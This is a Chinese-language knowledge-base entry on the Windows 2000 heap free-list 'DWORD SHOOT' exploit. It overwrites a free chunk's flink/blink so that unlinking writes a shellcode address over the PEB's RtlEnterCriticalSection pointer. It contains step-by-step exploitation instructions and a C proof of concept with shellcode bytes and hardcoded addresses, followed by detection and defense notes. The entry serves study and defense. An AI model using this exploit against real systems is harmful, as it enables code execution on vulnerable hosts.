---
id: binary-pwn-heap-windows-2000-dword-shoot-peb-rtlentercriticalsection
title: Windows 2000 空表空闲链表 DWORD SHOOT：堆溢出改空闲块 flink/blink 任意写 4 字节，覆盖 PEB 的 RtlEnterCriticalSection 指针
type: scenario
domain: binary
path: binary/pwn/heap
technique: windows-2000-free-list-dword-shoot-peb-rtlentercriticalsection
tags:
- pwn
- heap
- windows
- windows-2000
- dword-shoot
- free-list
- unlink
- peb
- arbitrary-write
- shellcode
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1364
  verified_at: '2026-12-18T14:54:24+08:00'
  notes: 已对照原文全文与img01-10核对：free[0..127]/free[n]为n*8字节、free[0]例外、摘链 node->blink->flink=node->flink、PEB 同步函数指针 0x7FFDF020（RtlLeaveCriticalSection 0x7FFDF024）、shellcode 自修复 MOV EAX,7FFDF020/MOV EBX,77F82060、HeapAlloc(200)+memcpy 0x200+HeapAlloc(8)、堆起始 0x360680、shellcode 入口 0x406030、原值 0x77F82060 与img06-10一致；PoC 长段弹窗 shellcode 以注释省略（已标明）。原文无受影响版本与 CVE（PC:win2000 为测试环境未入库）；无来源/URL残留；failwest 为原文 shellcode 弹窗字符串属样本行为描述。
url: /docs/binary/pwn/heap/binary-pwn-heap-windows-2000-dword-shoot-peb-rtlentercriticalsection/
draft: false
kb_aliases:
- DWORD SHOOT
- 空表 DWORD SHOOT
- Windows 堆空闲链表 DWORD SHOOT
- PEB 同步函数指针覆写
- RtlEnterCriticalSection 覆盖
- 空闲块 flink blink 任意写
---

## 一句话结论

Windows 2000 的 Win32 堆「空表」（free[0..127] 空闲双向链表）在分配时要摘除节点（`node->blink->flink = node->flink`）；堆溢出覆盖相邻空闲块的 flink/blink 后，这次摘除就变成 DWORD SHOOT——把 4 字节任意值写到任意地址。可把 PEB 中的 `RtlEnterCriticalSection` 函数指针（0x7FFDF020）改成 shellcode 地址，进程退出时 `ExitProcess` 调它即跳 shellcode。

## 原理

- **DWORD SHOOT**：向任意内存地址写入 4 字节任意数据（1 WORD = 4 bytes）。
- **空表（free list）**：Win32 堆把空闲块按大小分到 128 条双向链表 `free[0]..free[127]`，`free[n]` 管理 n*8 字节的块（`free[0]` 例外，管超过 127*8 的大块）。每块有 8 字节块头，其后是 8 字节的 flink/blink 前向、后向指针。
- **摘链即任意写**：从空闲链表取出一个块时，链表维护执行 `node->blink->flink = node->flink`（即 `*(node->blink) = node->flink`，flink 在结构偏移 0 处）。若堆溢出把相邻空闲块改成 `flink = shellcode 地址`、`blink = 目标地址`，随后分配该空闲块时就会在目标地址写入 shellcode 地址。
- **覆写目标：PEB 同步函数指针**：每个进程的 PEB 存着一对同步函数指针（`RtlEnterCriticalSection` / `RtlLeaveCriticalSection`），进程退出时会被 `ExitProcess` 调用。`RtlEnterCriticalSection` 的函数指针在 0x7FFDF020（Win2000）；把 0x7FFDF020 处的 4 字节改成 shellcode 入口地址，进程退出时调用它即跳到 shellcode。
- **shellcode 先自修复**：退出路径本身可能再调该函数，所以 shellcode 开头把 `[0x7FFDF020]` 写回原值（示例系统里 `RtlEnterCriticalSection` 真实地址 0x77F82060）：`MOV EAX,7FFDF020; MOV EBX,77F82060; MOV DWORD PTR DS:[EAX],EBX`，该地址要在目标机内存中查。
- **溢出落点**：`HeapAlloc(hp,HEAP_ZERO_MEMORY,200)` 之后紧跟一个空闲块，`memcpy(h1, shellcode, 0x200)` 写 512 字节越过 200 字节块，覆盖该空闲块的块头与 flink/blink；再 `HeapAlloc(hp,HEAP_ZERO_MEMORY,8)` 从这块分配时触发摘链。
- **调试提示**：代码中插 `__asm int 3` 让程序停在调试器（原文称用于避开调试态堆管理策略改变块结构、以看到原生堆结构）；堆起始 0x360680、shellcode 入口 0x406030、`[0x7FFDF020]` 原值 0x77F82060 都需在目标机调试确定，不是通用常量。

## 触发条件

- 32 位 Windows（Win2000/XP 时代）程序存在可覆盖相邻空闲块 flink/blink 的堆溢出，并在之后能从该空闲块再分配一次（触发摘链）；
- 堆布局/地址可知或可调试确定：能算出 shellcode 地址与相邻空闲块位置；
- 有可被 4 字节写入的目标地址（本例为 PEB 的 0x7FFDF020）；
- 无 SafeSEH/DEP/ASLR 等现代缓解（时代环境）。

## 利用步骤

1. `HeapCreate(0,0x1000,0x10000)` 建堆，`h1 = HeapAlloc(hp, HEAP_ZERO_MEMORY, 200)`；h1 后面紧挨空闲块。
2. 构造 0x200 字节溢出数据：shellcode（开头 4 条自修复指令）+ 填充 + 末尾 8 字节 `flink=shellcode 入口地址`、`blink=0x7FFDF020`（前面的块头/大小字段也按调试结果摆好）。
3. `memcpy(h1, shellcode, 0x200)` 溢出，覆盖相邻空闲块头与 flink/blink。
4. `HeapAlloc(hp, HEAP_ZERO_MEMORY, 8)` 从该空闲块分配，摘链执行 `*(0x7FFDF020) = shellcode 入口地址`——DWORD SHOOT 完成。
5. 程序 return，`ExitProcess` 调用 0x7FFDF020 处被改写的函数指针，跳 shellcode 执行（示例弹 "failwest" 对话框）。
6. OllyDbg 中确认堆起始 0x360680（h1 块 0x208 字节：0x200 数据 + 8 字节头）、shellcode 入口 0x406030、`[0x7FFDF020]` 原值 0x77F82060，并同步改 shellcode 里的立即数。

## PoC

```c
#include <windows.h>

char shellcode[]=
"\x90\x90\x90\x90\x90\x90\x90\x90"
"\x90\x90\x90\x90"
// 修复被 DWORD SHOOT 改写过的指针
"\xB8\x20\xF0\xFD\x7F"  // MOV EAX,7FFDF020
"\xBB\x60\x20\xF8\x77"  // MOV EBX,77F82060（RtlEnterCriticalSection 真实地址，需调试得出）
"\x89\x18"                // MOV DWORD PTR DS:[EAX],EBX
/* ...... 弹窗 shellcode（failwest），略 ...... */
"\x16\x01\x1A\x00\x00\x10\x00\x00"     // 空闲块头相关字段（按调试结果摆）
"\x30\x60\x40\x00\x20\xf0\xfd\x7f";   // 末 8 字节：flink=0x00406030(shellcode 入口)，blink=0x7FFDF020

main()
{
    HLOCAL h1 = 0, h2 = 0;
    HANDLE hp;
    hp = HeapCreate(0,0x1000,0x10000);
    h1 = HeapAlloc(hp,HEAP_ZERO_MEMORY,200);
    __asm int 3                 // 调试用中断：单步看原生堆结构
    memcpy(h1,shellcode,0x200); // 溢出：0x200=512 字节
    h2 = HeapAlloc(hp,HEAP_ZERO_MEMORY,8); // 从空闲块分配 → 摘链 → DWORD SHOOT
    return 0;                   // ExitProcess 调用 0x7FFDF020 → shellcode
}
```

## 变体与关联

- 变体：同一 DWORD SHOOT 原语也可打其它指针目标（PEB 的 `RtlLeaveCriticalSection` 0x7FFDF024、SEH 处理程序、其它函数指针表），凡是「4 字节写任意 4 字节地址」可改的控制数据都行。
- 关联：[[binary-pwn-heap-windows-nt-heap-unlink-fd-bk-pointer-self]]（Win10 Nt 堆 `HeapFree` 合并 unlink，改 fd/bk 让全局指针自指）、[[binary-pwn-heap-windows-heap-entry-xor-decrypt-peb-teb-stack-rop]]（Win10 堆头异或加密 + 取得任意读写后用 PEB 函数指针/UEF 覆盖）、[[binary-pwn-heap-glibc223-unsafe-unlink-chunks-array-got-system]]（Linux glibc 的 unlink 任意写对照）。
- 边界：仅适用于旧版 Windows（Win2000/XP 时代）未加固的 Win32 堆；Vista 之后 Nt 堆有块头 XOR 加密 cookie、Segment Heap 等，空表结构/摘链与校验不同，不能直接套用；地址随系统与 DLL 版本变化需重算。

## 检测与防御

- 修复根因：消除堆溢出（拷贝长度与分配大小匹配）；启用 `/GS`、SafeSEH、DEP、ASLR 等缓解。
- 堆加固：新系统 Nt 堆的块头加密、cookie 校验、Segment Heap 使旧式空表 DWORD SHOOT 不再直接成立。
- 检测：堆溢出异常后块头（size/flink/blink）被异常改写；PEB 同步函数指针区域（0x7FFDF020 附近）被写；进程退出时跳到非模块地址；EDR 监控堆溢出与 PEB 写入行为。
